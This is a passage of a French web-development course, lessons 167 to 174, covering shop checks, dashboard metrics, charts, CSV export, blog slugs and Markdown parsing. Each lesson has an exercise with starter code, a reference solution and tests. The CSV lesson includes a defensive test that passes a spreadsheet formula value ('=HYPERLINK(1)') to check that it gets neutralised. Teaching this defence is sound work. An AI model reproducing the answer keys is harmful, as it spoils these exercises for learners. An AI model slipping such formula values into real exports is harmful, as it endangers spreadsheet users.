    <div>
      {variantes.map((v) => <button key={v.ref} onClick={() => setRef(v.ref)}>{v.taille} {v.couleur}</button>)}
      <button onClick={() => ajouter(ref)}>Ajouter</button>
    </div>
  );
}
@solution
import { useState } from "react";

const AXES = [["taille", "Taille"], ["couleur", "Couleur"]];

export default function Choix({ variantes, ajouter }) {
  const [choix, setChoix] = useState({});

  const possible = (essai) => variantes.find((v) => v.stock > 0 && Object.entries(essai).every(([axe, valeur]) => v[axe] === valeur));
  const choisie = choix.taille && choix.couleur ? possible(choix) : null;

  return (
    <div>
      {AXES.map(([axe, titre]) => (
        <fieldset key={axe}>
          <legend>{titre}</legend>
          {[...new Set(variantes.map((v) => v[axe]))].map((valeur) => (
            <label key={valeur}>
              <input
                type="radio"
                name={axe}
                value={valeur}
                checked={choix[axe] === valeur}
                disabled={!possible({ ...choix, [axe]: valeur })}
                onChange={() => setChoix({ ...choix, [axe]: valeur })}
              />
              {valeur}
            </label>
          ))}
        </fieldset>
      ))}
      <button disabled={!choisie} onClick={() => ajouter(choisie.ref)}>
        {choisie ? `Ajouter — ${choisie.prix} F` : "Choisis une taille et une couleur"}
      </button>
    </div>
  );
}
@tests
const v = (taille, couleur, stock, prix = 8000) => ({ ref: `${taille}-${couleur}`, taille, couleur, prix, stock });
const V = [v("M", "noir", 4), v("M", "rouge", 0), v("L", "rouge", 2, 9000), v("XL", "noir", 0)]; const mis = [];
const radio = (x) => $(`input[value="${x}"]`);
test("Deux groupes nommés, rien de choisi", async () => { await monte(<Choix variantes={V} ajouter={(r) => mis.push(r)} />); egal($$("legend").map((l) => l.textContent.trim()), ["Taille", "Couleur"]); egal($$("input[type=radio]").length, 5); ok(!$("input:checked"), "un choix est déjà fait"); ok($("button").disabled && texte("button").includes("Choisis une taille et une couleur"), "bouton"); });
test("Une taille épuisée partout est désactivée", () => egal(["M", "L", "XL"].map((x) => radio(x).disabled), [false, false, true]));
test("Choisir M désactive le rouge", async () => { await clic(radio("M")); egal([radio("noir").disabled, radio("rouge").disabled], [false, true]); });
test("Le prix suit la variante", async () => { await clic(radio("noir")); ok(!$("button").disabled && texte("button").includes("Ajouter — 8000 F"), texte("button")); ok(radio("L").disabled, "L n’existe pas en noir"); });
test("La bonne référence est ajoutée", async () => { await clic("button"); egal(mis, ["M-noir"]); });

# 167 | Boutique : relire et livrer
Ta boutique fonctionne. Dernier jour : la rendre digne de confiance.
## Les essais qui comptent
1. Le dernier article, dans deux navigateurs en même temps.
2. Un paiement refusé, puis réussi.
3. L'onglet fermé au milieu du paiement.
4. Un prix changé pendant que quelqu'un a le panier ouvert.
5. Une commande annulée : le stock revient-il ?
## Ce que la loi demande souvent
Qui vend et comment le joindre, le prix complet, les conditions de retour, l'usage des données. Ces règles varient d'un pays à l'autre : renseigne-toi sur le tien avant d'ouvrir.
## Le reçu
Numéro, date, lignes, réductions, livraison, total, moyen de paiement. Les numéros de facture se suivent **sans trou** : on n'en supprime jamais, on émet un avoir.
## Les chiffres utiles
Sur 100 visiteurs, combien voient un produit, l'ajoutent, commencent à payer, paient ? L'étape où l'on perd le plus de monde est ton prochain travail.
> Avant les vraies ventes, fais acheter un ami avec un petit montant réel. Puis rembourse-le. Tu auras testé tout le trajet, argent compris.
@points
- Jouer les cinq essais
- Écrire un reçu complet
- Mesurer où les gens abandonnent
- Réussir l'exercice de l'entonnoir
@exercice js
Écris `entonnoir(evenements, etapes)`. Un événement : `{ visiteur, etape, date }` (dans le désordre, avec des répétitions). Un visiteur compte pour une étape seulement s'il a passé toutes les précédentes **dans l'ordre du temps** (une même date convient). Rends `[{ etape, nombre, garde }]`, où `garde` est le pourcentage arrondi par rapport à l'étape **précédente** (100 pour la première, 0 s'il n'y avait personne). Puis `pireEtape(resultats)` : le nom de l'étape où l'on perd le plus grand **nombre** de personnes (`null` si personne ne part).
@depart
function entonnoir(evenements, etapes) {
  return etapes.map((etape) => ({ etape, nombre: evenements.filter((e) => e.etape === etape).length, garde: 100 }));
}

function pireEtape(resultats) {
  return resultats[0].etape;
}
@solution
function avancee(evenements, etapes) {
  let faites = 0;
  let depuis = -Infinity;
  while (faites < etapes.length) {
    const dates = evenements.filter((e) => e.etape === etapes[faites] && e.date >= depuis).map((e) => e.date);
    if (dates.length === 0) break;
    depuis = Math.min(...dates);
    faites += 1;
  }
  return faites;
}

function entonnoir(evenements, etapes) {
  const parVisiteur = Map.groupBy(evenements, (e) => e.visiteur);
  const avancees = [...parVisiteur.values()].map((liste) => avancee(liste, etapes));
  const nombres = etapes.map((_, i) => avancees.filter((a) => a > i).length);
  return etapes.map((etape, i) => ({
    etape,
    nombre: nombres[i],
    garde: i === 0 ? 100 : nombres[i - 1] ? Math.round((nombres[i] * 100) / nombres[i - 1]) : 0,
  }));
}

function pireEtape(resultats) {
  let pire = null;
  let perte = 0;
  for (let i = 1; i < resultats.length; i += 1) {
    const partis = resultats[i - 1].nombre - resultats[i].nombre;
    if (partis > perte) [pire, perte] = [resultats[i].etape, partis];
  }
  return pire;
}
@tests
const S = ["voir", "ajouter", "payer"]; const e = (visiteur, etape, date) => ({ visiteur, etape, date });
const E = [e("a", "payer", 3), e("a", "voir", 1), e("a", "ajouter", 2), e("a", "voir", 9), e("b", "voir", 1), e("b", "voir", 2), e("c", "voir", 5), e("c", "ajouter", 5), e("d", "voir", 1), e("d", "payer", 2), e("e", "ajouter", 1), e("e", "voir", 2)];
test("Les personnes, pas les clics", () => egal(entonnoir(E, S).map((r) => r.nombre), [5, 2, 1]));
test("Les pourcentages", () => egal(entonnoir(E, S).map((r) => r.garde), [100, 40, 50]));
test("L’ordre du temps compte", () => egal(entonnoir([e("x", "ajouter", 1), e("x", "voir", 2)], S).map((r) => r.nombre), [1, 0, 0]));
test("Revenir plus tard compte aussi", () => egal(entonnoir([e("x", "ajouter", 1), e("x", "voir", 2), e("x", "ajouter", 3)], S).map((r) => r.nombre), [1, 1, 0]));
test("La pire étape", () => { egal(pireEtape(entonnoir(E, S)), "ajouter"); egal(pireEtape([{ etape: "voir", nombre: 3 }, { etape: "payer", nombre: 3 }]), null); });
test("Personne", () => egal(entonnoir([], S).map((r) => r.garde), [100, 0, 0]));

# 168 | Tableau de bord : quoi montrer
Un tableau de bord n'est pas un mur de graphiques. C'est la réponse à une question que quelqu'un se pose chaque matin.
## Partir de la décision
« Qui regarde, et que va-t-il **faire** ensuite ? » Un chiffre qui ne change aucune décision prend de la place.
| Personne | Question | Action |
|---|---|---|
| la gérante | vend-on mieux qu'hier ? | lancer une promotion |
| l'atelier | quoi préparer ? | emballer |
| le support | qui attend ? | répondre |
## Un chiffre seul ne dit rien
« 1 240 000 F » : bien ou mal ? Compare à la **même** période : ce lundi avec lundi dernier, pas avec dimanche. Et compare un mois en cours aux **mêmes jours** du mois d'avant, pas au mois entier.
## Choisir la bonne forme
- évolution dans le temps → courbe ;
- comparer des catégories → barres horizontales, triées ;
- part d'un tout → une barre découpée, rarement un camembert ;
- un seul chiffre → un grand nombre, avec sa comparaison.
L'axe d'un graphique en barres commence à **zéro** : sinon, 2 % de différence ressemblent au double.
> Commence par quatre blocs au plus. Ajoute-en un seulement quand quelqu'un le réclame deux fois.
@points
- Écrire la question à laquelle l'écran répond
- Comparer des périodes comparables
- Choisir la forme selon la donnée
- Réussir l'exercice des périodes
@exercice js
Les dates sont des textes `"AAAA-MM-JJ"`. Écris `periodes(aujourdhui, genre)` → `{ debut, fin, avantDebut, avantFin }` : `"jour"` se compare au **même jour de la semaine passée** ; `"semaine"` (du lundi à aujourd'hui) aux mêmes jours de la semaine d'avant ; `"mois"` (du 1er à aujourd'hui) aux mêmes dates du mois d'avant, sans dépasser sa fin. Puis `evolution(avant, maintenant)` : le pourcentage arrondi, `null` si `avant` vaut 0.
@depart
function periodes(aujourdhui, genre) {
  return { debut: aujourdhui, fin: aujourdhui, avantDebut: aujourdhui, avantFin: aujourdhui };
}

function evolution(avant, maintenant) {
  return (maintenant / avant) * 100;
}
@solution
const JOUR = 86_400_000;
const lire = (texte) => new Date(`${texte}T00:00:00Z`);
const ecrire = (date) => date.toISOString().slice(0, 10);
const plus = (texte, jours) => ecrire(new Date(lire(texte).getTime() + jours * JOUR));

function periodes(aujourdhui, genre) {
  if (genre === "mois") {
    const [annee, mois, jour] = aujourdhui.split("-").map(Number);
    const dernier = new Date(Date.UTC(annee, mois - 1, 0)).getUTCDate();
    return {
      debut: `${aujourdhui.slice(0, 8)}01`,
      fin: aujourdhui,
      avantDebut: ecrire(new Date(Date.UTC(annee, mois - 2, 1))),
      avantFin: ecrire(new Date(Date.UTC(annee, mois - 2, Math.min(jour, dernier)))),
    };
  }
  const depuisLundi = (lire(aujourdhui).getUTCDay() + 6) % 7;
  const debut = genre === "semaine" ? plus(aujourdhui, -depuisLundi) : aujourdhui;
  return { debut, fin: aujourdhui, avantDebut: plus(debut, -7), avantFin: plus(aujourdhui, -7) };
}

function evolution(avant, maintenant) {
  return avant === 0 ? null : Math.round(((maintenant - avant) * 100) / avant);
}
@tests
const p = (j, g) => { const x = periodes(j, g); return [x.debut, x.fin, x.avantDebut, x.avantFin]; };
test("Un jour, comparé à la semaine passée", () => egal(p("2026-12-27", "jour"), ["2026-12-27", "2026-12-27", "2026-12-20", "2026-12-20"]));
test("La semaine commence lundi, même un dimanche", () => { egal(p("2026-12-27", "semaine"), ["2026-12-21", "2026-12-27", "2026-12-14", "2026-12-20"]); egal(p("2026-12-21", "semaine"), ["2026-12-21", "2026-12-21", "2026-12-14", "2026-12-14"]); });
test("Le mois, aux mêmes dates", () => egal(p("2026-12-10", "mois"), ["2026-12-01", "2026-12-10", "2026-11-01", "2026-11-10"]));
test("Fin de mois et changement d’année", () => { egal(p("2026-03-31", "mois"), ["2026-03-01", "2026-03-31", "2026-02-01", "2026-02-28"]); egal(p("2027-01-05", "mois"), ["2027-01-01", "2027-01-05", "2026-12-01", "2026-12-05"]); });
test("L’évolution", () => egal([evolution(200, 250), evolution(200, 150), evolution(0, 50), evolution(300, 300)], [25, -25, null, 0]));

# 169 | Tableau de bord : les chiffres de la base
Les écrans d'administration posent les questions les plus lourdes : « tout, sur un an, par jour ». Sans précaution, ils ralentissent la boutique des clients.
## Les jours sans vente
La base ne rend que les jours où il y a eu des ventes. Si tu traces cela, la courbe saute les creux et **ment**. Ajoute des zéros pour les jours manquants.
## Le bon fuseau
Une vente à 0 h 30 à Brazzaville est à 23 h 30 UTC, la **veille**. Regroupe par jour **local**, sinon les chiffres du matin sont faux.
```
{ $dateToString: { date: "$date", format: "%Y-%m-%d", timezone: "Africa/Brazzaville" } }
```
## Préparer d'avance
Pour un an de ventes, calcule chaque nuit une ligne par jour (`ventes_par_jour`), et additionne 365 lignes au lieu de 400 000 commandes. Aujourd'hui seul se calcule en direct.
## Protéger
Cette page montre tout : vérifie le rôle à **chaque** requête, et note qui a consulté ou exporté des données de clients.
> Écris sous chaque chiffre comment il est calculé : « commandes payées, remboursements déduits ». Deux écrans qui se contredisent font perdre confiance dans les deux.
@points
- Remplir les jours vides par zéro
- Regrouper selon le fuseau local
- Préparer les gros calculs la nuit
- Réussir l'exercice des ventes par jour
@exercice js
Écris `parJour(ventes, { debut, fin, fuseau })`, avec des ventes `{ date: "2026-12-27T23:30:00Z", montant, rembourse? }`. Rends `[{ jour, total, nombre }]` pour **chaque** jour de `debut` à `fin` compris, dans l'ordre, selon la date **locale** du fuseau ; `total` déduit `rembourse`. Puis `glissante(jours, n)` : la moyenne arrondie de `total` sur les `n` derniers jours, celui-ci compris, ou `null` tant qu'il n'y a pas `n` jours.
@depart
function parJour(ventes, { debut, fin, fuseau }) {
  const jours = {};
  for (const v of ventes) {
    const jour = v.date.slice(0, 10);
    jours[jour] = (jours[jour] ?? 0) + v.montant;
  }
  return Object.entries(jours).map(([jour, total]) => ({ jour, total }));
}

function glissante(jours, n) {
  return jours.map((j) => j.total);
}
@solution
function parJour(ventes, { debut, fin, fuseau }) {
  const local = new Intl.DateTimeFormat("en-CA", { timeZone: fuseau, year: "numeric", month: "2-digit", day: "2-digit" });
  const jours = new Map();
  for (let d = new Date(`${debut}T00:00:00Z`); d.toISOString().slice(0, 10) <= fin; d.setUTCDate(d.getUTCDate() + 1)) {
    const jour = d.toISOString().slice(0, 10);
    jours.set(jour, { jour, total: 0, nombre: 0 });
  }
  for (const { date, montant, rembourse = 0 } of ventes) {
    const ligne = jours.get(local.format(new Date(date)));
    if (!ligne) continue;
    ligne.total += montant - rembourse;
    ligne.nombre += 1;
  }
  return [...jours.values()];
}

function glissante(jours, n) {
  return jours.map((_, i) => {
    if (i + 1 < n) return null;
    const somme = jours.slice(i + 1 - n, i + 1).reduce((s, j) => s + j.total, 0);
    return Math.round(somme / n);
  });
}
@tests
const V = [{ date: "2026-12-29T10:00:00Z", montant: 900 }, { date: "2026-12-26T12:00:00Z", montant: 1000, rembourse: 400 }, { date: "2026-12-26T23:30:00Z", montant: 500 }, { date: "2026-12-20T10:00:00Z", montant: 7 }];
const R = { debut: "2026-12-26", fin: "2026-12-29", fuseau: "Africa/Brazzaville" };
test("Chaque jour est là, même vide", () => egal(parJour(V, R).map((j) => j.jour), ["2026-12-26", "2026-12-27", "2026-12-28", "2026-12-29"]));
test("Le fuseau local décide du jour", () => egal(parJour(V, R).map((j) => [j.total, j.nombre]), [[600, 1], [500, 1], [0, 0], [900, 1]]));
test("Un autre fuseau, un autre jour", () => egal(parJour(V, { ...R, fuseau: "UTC" }).map((j) => j.total), [1100, 0, 0, 900]));
test("Le passage du mois", () => egal(parJour([], { debut: "2026-02-27", fin: "2026-03-02", fuseau: "UTC" }).map((j) => j.jour), ["2026-02-27", "2026-02-28", "2026-03-01", "2026-03-02"]));
test("La moyenne glissante", () => egal(glissante(parJour(V, R), 3), [null, null, 367, 467]));

# 170 | Tableau de bord : un graphique lisible par tous
Une bibliothèque dessine un graphique en trois lignes. Fais-en un **une fois** toi-même en SVG : tu comprendras ce qu'elle fait, et quand elle te trompe.
## Du chiffre au pixel
C'est une règle de trois. Le 0 de SVG est **en haut** : il faut renverser.
```
const y = hauteur - (valeur / max) * hauteur;
```
Pour `max`, prends un nombre rond au-dessus du plus grand : 1 240 → 1 500. Les graduations deviennent lisibles.
## Pour ceux qui ne le voient pas
Un graphique est une image. Donne-lui un nom qui **conclut**, et mets les données dans un tableau à côté :
```
<svg role="img" aria-label="Ventes : en hausse, de 200 à 900 F en 4 jours">
```
Ne distingue jamais deux courbes par la seule couleur : écris leur nom au bout de la ligne. Environ un homme sur douze distingue mal le rouge du vert.
## Au survol, au doigt, au clavier
L'infobulle aide, mais n'y cache rien d'important : sur un téléphone, il n'y a pas de survol.
> Un graphique dans un cadre de 320 pixels n'a pas la place pour 30 étiquettes. Montre la première, la dernière et le maximum.
@points
- Transformer une valeur en position
- Choisir un maximum rond
- Donner un nom et un tableau au graphique
- Réussir l'exercice des barres
@exercice react
Écris `maxRond(n)` : le plus petit nombre de la forme 1, 2, 2,5 ou 5 × une puissance de 10 qui soit ≥ `n` (1 si `n` ≤ 0). Puis `Barres({ titre, donnees })`, avec `[{ nom, valeur }]` : un `svg` (`role="img"`, `viewBox="0 0 300 100"`, `aria-label` = titre + « : maximum NOM, VALEUR »), un `rect` par donnée, dont la hauteur suit `maxRond` du plus grand sur 100, posé sur le bas, sans chevauchement ; et un `table` avec une ligne `tbody tr` par donnée.
@depart
export function maxRond(n) {
  return n;
}

export default function Barres({ titre, donnees }) {
  return (
    <svg>
      {donnees.map((d, i) => <rect key={d.nom} x={i * 10} y={0} width={10} height={d.valeur} />)}
    </svg>
  );
}
@solution
export function maxRond(n) {
  if (n <= 0) return 1;
  const puissance = 10 ** Math.floor(Math.log10(n));
  const pas = [1, 2, 2.5, 5, 10].find((p) => p * puissance >= n);
  return pas * puissance;
}

export default function Barres({ titre, donnees }) {
  const plusGrand = donnees.reduce((a, b) => (b.valeur > a.valeur ? b : a));
  const max = maxRond(plusGrand.valeur);
  const place = 300 / donnees.length;
  return (
    <figure>
      <svg role="img" viewBox="0 0 300 100" aria-label={`${titre} : maximum ${plusGrand.nom}, ${plusGrand.valeur}`}>
        {donnees.map((d, i) => {
          const hauteur = (d.valeur / max) * 100;
          return <rect key={d.nom} x={i * place + place * 0.1} y={100 - hauteur} width={place * 0.8} height={hauteur} fill="currentColor" />;
        })}
      </svg>
      <table>
        <caption>{titre}</caption>
        <thead>
          <tr><th scope="col">Nom</th><th scope="col">Valeur</th></tr>
        </thead>
        <tbody>
          {donnees.map((d) => (
            <tr key={d.nom}><th scope="row">{d.nom}</th><td>{d.valeur}</td></tr>
          ))}
        </tbody>
      </table>
    </figure>
  );
}
@tests
test("Un maximum rond", () => egal([maxRond(1240), maxRond(180), maxRond(23), maxRond(5), maxRond(51), maxRond(1000), maxRond(0)], [2000, 200, 25, 5, 100, 1000, 1]));
const D = [{ nom: "Lun", valeur: 100 }, { nom: "Mar", valeur: 180 }, { nom: "Mer", valeur: 0 }]; const lu = (r) => ["x", "y", "width", "height"].map((a) => Number(r.getAttribute(a)));
test("Une barre par jour, à la bonne hauteur", async () => { await monte(<Barres titre="Ventes" donnees={D} />); egal($$("rect").map((r) => lu(r)[3]), [50, 90, 0]); });
test("Elles sont posées sur le bas", () => ok($$("rect").every((r) => Math.abs(lu(r)[1] + lu(r)[3] - 100) < 0.01), "une barre flotte"));
test("Elles ne se chevauchent pas et tiennent dans le cadre", () => { const b = $$("rect").map(lu); ok(b.every((r, i) => r[2] > 0 && (!b[i + 1] || r[0] + r[2] <= b[i + 1][0] + 0.01) && r[0] + r[2] <= 300.01), JSON.stringify(b)); });
test("Le graphique a un nom qui conclut", () => egal([$("svg").getAttribute("role"), $("svg").getAttribute("aria-label")], ["img", "Ventes : maximum Mar, 180"]));
test("Un tableau donne les mêmes chiffres", () => { egal($$("tbody tr").length, 3); ok($$("tbody tr")[1].textContent.includes("180"), "valeur absente"); });

# 171 | Tableau de bord : agir sur beaucoup de lignes
Un écran d'administration sert surtout à **agir** : expédier 40 commandes, corriger 12 prix. Un écran où l'on clique 40 fois est un écran raté.
## La sélection
- Cocher la case du haut coche la page, pas les 12 000 lignes. Propose ensuite « Sélectionner les 12 000 ».
- `Maj` + clic coche tout ce qui est entre les deux.
- Dis toujours combien : « 40 commandes sélectionnées ».
- La case du haut a **trois** états : vide, pleine, partielle (`indeterminate`).
## Une action en lot
Sur 40 commandes, 38 passent et 2 échouent. Ne dis ni « réussi » ni « erreur » : « 38 expédiées. 2 n'ont pas pu l'être : » avec la liste et la raison, encore sélectionnées pour réessayer.
## Exporter
Un export CSV s'ouvre dans Excel. Deux pièges : les virgules et guillemets **dans** les données, et une cellule qui commence par `=`, qu'Excel exécute comme une formule. On la neutralise avec une apostrophe.
> Une action sur beaucoup de lignes mérite une confirmation qui dit le nombre et ce qui va se passer. Et si possible, un « Annuler » pendant quelques secondes.
@points
- Gérer les trois états de la case du haut
- Annoncer un résultat partiel honnêtement
- Exporter un CSV sans piège
- Réussir l'exercice du lot
@exercice js
Écris `cocher(selection, lignes, id, { dernier, maj })` : une **nouvelle** `Set`. Sans `maj`, on inverse `id` ; avec `maj` et `dernier`, on ajoute tout ce qui est entre les deux dans l'ordre de `lignes`. Puis `enLot(ids, agir)` → `{ reussis, rates: [{ id, raison }] }`, au plus **3 à la fois**, dans l'ordre des `ids`. Enfin `csv(lignes, colonnes)`, séparé par `;`, fins de ligne `\r\n`, avec l'en-tête : guillemets autour d'une valeur qui contient `;`, `"` ou un saut de ligne (les `"` doublés), et `'` devant un **texte** qui commence par `=`, `+`, `-` ou `@`.
@depart
function cocher(selection, lignes, id, { dernier, maj } = {}) {
  selection.add(id);
  return selection;
}

async function enLot(ids, agir) {
  await Promise.all(ids.map(agir));
  return { reussis: ids, rates: [] };
}

function csv(lignes, colonnes) {
  return lignes.map((l) => colonnes.map((c) => l[c]).join(";")).join("\n");
}
@solution
function cocher(selection, lignes, id, { dernier, maj } = {}) {
  const suite = new Set(selection);
  if (maj && lignes.includes(dernier)) {
    const [a, b] = [lignes.indexOf(dernier), lignes.indexOf(id)].sort((x, y) => x - y);
    for (const un of lignes.slice(a, b + 1)) suite.add(un);
  } else if (!suite.delete(id)) suite.add(id);
  return suite;
}

async function enLot(ids, agir) {
  const raisons = new Map();
  let suivant = 0;
  async function travailler() {
    while (suivant < ids.length) {
      const id = ids[suivant++];
      try {
        await agir(id);
      } catch (erreur) {
        raisons.set(id, erreur.message);
      }
    }
  }
  await Promise.all([travailler(), travailler(), travailler()]);
  return {
    reussis: ids.filter((id) => !raisons.has(id)),
    rates: ids.filter((id) => raisons.has(id)).map((id) => ({ id, raison: raisons.get(id) })),
  };
}

function cellule(valeur) {
  let texte = String(valeur ?? "");
  if (typeof valeur === "string" && /^[=+\-@]/.test(texte)) texte = `'${texte}`;
  return /[;"\r\n]/.test(texte) ? `"${texte.replaceAll('"', '""')}"` : texte;
}

function csv(lignes, colonnes) {
  return [colonnes, ...lignes.map((l) => colonnes.map((c) => l[c]))].map((l) => l.map(cellule).join(";")).join("\r\n");
}
@tests
const L = ["a", "b", "c", "d", "e"]; const s0 = new Set(["b"]);
test("Cocher et décocher", () => { egal([...cocher(s0, L, "d")], ["b", "d"]); egal([...cocher(s0, L, "b")], []); egal(s0.size, 1, "la sélection d’origine a changé"); });
test("Maj prend tout l’intervalle, dans les deux sens", () => { egal([...cocher(new Set(["b"]), L, "d", { dernier: "b", maj: true })].sort(), ["b", "c", "d"]); egal([...cocher(new Set(["d"]), L, "b", { dernier: "d", maj: true })].sort(), ["b", "c", "d"]); });
test("Un lot dit ce qui a échoué", async () => { const r = await enLot([1, 2, 3, 4, 5], async (id) => { await pause(id === 1 ? 20 : 2); if (id % 2 === 0) throw new Error(`stock ${id}`); }); egal(r, { reussis: [1, 3, 5], rates: [{ id: 2, raison: "stock 2" }, { id: 4, raison: "stock 4" }] }); });
test("Trois à la fois, pas plus", async () => { let en = 0, max = 0; await enLot([1, 2, 3, 4, 5, 6, 7, 8], async () => { en += 1; max = Math.max(max, en); await pause(5); en -= 1; }); egal(max, 3); });
test("Un CSV que tout le monde lit", () => egal(csv([{ nom: 'Awa ; "la" chef', solde: -50 }, { nom: "=HYPERLINK(1)", solde: null }], ["nom", "solde"]), 'nom;solde\r\n"Awa ; ""la"" chef";-50\r\n\'=HYPERLINK(1);'));

# 172 | Blog : écrire et ranger des articles
Quatre jours pour une plateforme de blog. Le cœur : un texte, écrit par quelqu'un, lu par beaucoup.
## Dans quel format ranger ?
Le **Markdown** : lisible tel quel, facile à déplacer, sans danger tant qu'on le convertit prudemment (jour 152). Ne range pas le HTML produit par un éditeur : tu dépendrais de cet éditeur pour toujours.
## Une adresse qui dure
`/blog/apprendre-react-en-2026` se lit et se partage. On appelle cette partie le **slug**.
- Minuscules, sans accents, des tirets.
- Unique : `mon-article`, puis `mon-article-2`.
- **Il ne change pas** quand le titre change. Des gens ont gardé le lien. S'il doit changer, redirige l'ancien en 301.
## Brouillon, publié, programmé
Un article programmé n'est pas un état à part : c'est un article publié dont la date est dans le **futur**. Le filtre fait tout : `publieLe <= maintenant`. Aucune tâche à lancer à minuit.
> Enregistre le brouillon tout seul, toutes les quelques secondes. Perdre une heure d'écriture, c'est perdre un auteur.
@points
- Ranger en Markdown
- Garder une adresse stable
- Programmer avec une simple date
- Réussir l'exercice des adresses
@exercice js
Écris `slug(titre, pris)` : minuscules, sans accents (`œ` → `oe`, `æ` → `ae`), tout le reste devient un seul tiret, 60 caractères au plus **sans couper un mot** (sauf s'il est seul), `"article"` si rien ne reste, et `-2`, `-3`… si `pris` (une `Set`) le contient. Puis `visibles(articles, maintenant)` : publiés (`publieLe` non nul) et déjà parus, du plus récent au plus ancien. Et `lecture(texte)` : les minutes de lecture à 200 mots par minute, 1 au moins, sans compter les blocs ```` ``` ````.
@depart
function slug(titre, pris = new Set()) {
  return titre.toLowerCase().replace(" ", "-");
}

function visibles(articles, maintenant) {
  return articles.filter((a) => a.publieLe);
}

function lecture(texte) {
  return texte.length / 200;
}
@solution
function slug(titre, pris = new Set()) {
  const mots = titre
    .toLowerCase()
    .replaceAll("œ", "oe")
    .replaceAll("æ", "ae")
    .normalize("NFD")
    .replace(/\p{M}/gu, "")
    .split(/[^a-z0-9]+/)
    .filter(Boolean);
  let base = (mots.shift() ?? "article").slice(0, 60);
  for (const mot of mots) {
    if (base.length + 1 + mot.length > 60) break;
    base += `-${mot}`;
  }
  let essai = base;
  for (let n = 2; pris.has(essai); n += 1) essai = `${base}-${n}`;
  return essai;
}

function visibles(articles, maintenant) {
  return articles.filter((a) => a.publieLe !== null && a.publieLe <= maintenant).sort((a, b) => b.publieLe - a.publieLe);
}

function lecture(texte) {
  const mots = texte.replace(/```[\s\S]*?```/g, " ").split(/\s+/).filter(Boolean).length;
  return Math.max(1, Math.ceil(mots / 200));
}
@tests
test("Accents, ligatures, ponctuation", () => egal(["L’été à Oyo !", "Cœur & Âme", "  React  —  2026 ", "你好", "C++"].map((t) => slug(t)), ["l-ete-a-oyo", "coeur-ame", "react-2026", "article", "c"]));
test("Deux articles, deux adresses", () => egal(slug("Mon article", new Set(["mon-article", "mon-article-2"])), "mon-article-3"));
test("Pas de mot coupé", () => { const s = slug("apprendre ".repeat(12)); ok(s.length <= 60 && s.split("-").every((m) => m === "apprendre"), s); egal(slug("a".repeat(80)).length, 60); });
test("Un article programmé attend son heure", () => { const A = Object.freeze([{ id: 1, publieLe: 10 }, { id: 2, publieLe: null }, { id: 3, publieLe: 50 }, { id: 4, publieLe: 30 }]); egal(visibles(A, 30).map((a) => a.id), [4, 1]); egal(visibles(A, 50).map((a) => a.id), [3, 4, 1]); });
test("Le temps de lecture ignore le code", () => egal([lecture("mot ".repeat(401)), lecture(""), lecture(`mot ${"```js\n" + "x ".repeat(999) + "\n```"}`)], [3, 1, 1]));

# 173 | Blog : du Markdown à l'écran
Convertir du Markdown, c'est écrire un petit **traducteur** : du texte entre, une structure sort. Ta première rencontre avec ce que font les compilateurs.
## Deux temps
1. **Les blocs** : titres, listes, paragraphes, code. On coupe par lignes.
2. **Dans les lignes** : gras, liens, `code`.
Le premier rend un arbre d'objets, sans HTML :
```
[
  { type: "titre", niveau: 2, texte: "Commencer" },
  { type: "liste", lignes: ["installer", "lancer"] },
]
```
L'écran affiche ensuite cet arbre avec des composants React. Le même arbre peut donner un e-mail, un PDF ou un résumé.
## Les blocs de code d'abord
Dans un bloc de code, `# ceci` n'est pas un titre. Dès que tu vois ```` ``` ````, prends tout jusqu'à la fermeture, sans rien interpréter.
## Un sommaire gratuit
Avec l'arbre, la table des matières est une ligne : les blocs `titre`. Donne-leur un identifiant, et chaque section a son lien.
> Dans un vrai projet, utilise `markdown-it` ou `remark` : les cas tordus sont nombreux. En écrire un petit t'apprend à les comprendre.
@points
- Séparer la lecture et l'affichage
- Traiter les blocs de code en premier
- Tirer un sommaire de l'arbre
- Réussir l'exercice du traducteur
@exercice js
Écris `lire(markdown)`, qui rend un tableau de blocs : `{ type: "titre", niveau, texte }` (`#` à `###` suivi d'un espace), `{ type: "liste", lignes }` (lignes qui commencent par `- `, à la suite), `{ type: "code", langage, texte }` (entre ```` ``` ````, `langage` vide si absent, jusqu'à la fin si jamais fermé), et `{ type: "texte", texte }` (lignes à la suite, réunies par une espace). Les lignes vides séparent. Puis `sommaire(blocs)` : `[{ niveau, texte }]`.
@depart
function lire(markdown) {
  return markdown.split("\n").map((texte) => ({ type: "texte", texte }));
}

function sommaire(blocs) {
  return [];
}
@solution
const TITRE = /^(#{1,3}) (.+)$/;
const special = (ligne) => !ligne.trim() || TITRE.test(ligne) || ligne.startsWith("- ") || ligne.startsWith("```");

function lire(markdown) {
  const lignes = markdown.split("\n");
  const blocs = [];
  let i = 0;
  const prendre = (test) => {
    const debut = i;
    while (i < lignes.length && test(lignes[i])) i += 1;
    return lignes.slice(debut, i);
  };

  while (i < lignes.length) {
    const ligne = lignes[i];
    const titre = ligne.match(TITRE);
    if (!ligne.trim()) i += 1;
    else if (ligne.startsWith("```")) {
      i += 1;
      blocs.push({ type: "code", langage: ligne.slice(3).trim(), texte: prendre((l) => !l.startsWith("```")).join("\n") });
      i += 1;
    } else if (titre) {
      blocs.push({ type: "titre", niveau: titre[1].length, texte: titre[2].trim() });
      i += 1;
    } else if (ligne.startsWith("- ")) blocs.push({ type: "liste", lignes: prendre((l) => l.startsWith("- ")).map((l) => l.slice(2)) });
    else blocs.push({ type: "texte", texte: prendre((l) => !special(l)).map((l) => l.trim()).join(" ") });
  }
  return blocs;
}

function sommaire(blocs) {
  return blocs.filter((b) => b.type === "titre").map(({ niveau, texte }) => ({ niveau, texte }));
}
@tests
const F = "```";
test("Titres et paragraphes", () => egal(lire("# Bonjour\nune ligne\nune autre\n\nautre bloc"), [{ type: "titre", niveau: 1, texte: "Bonjour" }, { type: "texte", texte: "une ligne une autre" }, { type: "texte", texte: "autre bloc" }]));
test("Une liste, puis du texte", () => egal(lire("- un\n- deux\nfin"), [{ type: "liste", lignes: ["un", "deux"] }, { type: "texte", texte: "fin" }]));
test("Dans le code, rien n’est interprété", () => egal(lire(`${F}js\n# pas un titre\n\n- ni une liste\n${F}\nfin`), [{ type: "code", langage: "js", texte: "# pas un titre\n\n- ni une liste" }, { type: "texte", texte: "fin" }]));
test("Un bloc jamais fermé va jusqu’à la fin", () => egal(lire(`${F}\na\nb`), [{ type: "code", langage: "", texte: "a\nb" }]));
test("Ce qui ressemble à un titre n’en est pas un", () => egal(lire("#sans espace\n#### trop"), [{ type: "texte", texte: "#sans espace #### trop" }]));
test("Le sommaire", () => egal(sommaire(lire("# A\ntexte\n## B\n- # C")), [{ niveau: 1, texte: "A" }, { niveau: 2, texte: "B" }]));

# 174 | Blog : les commentaires
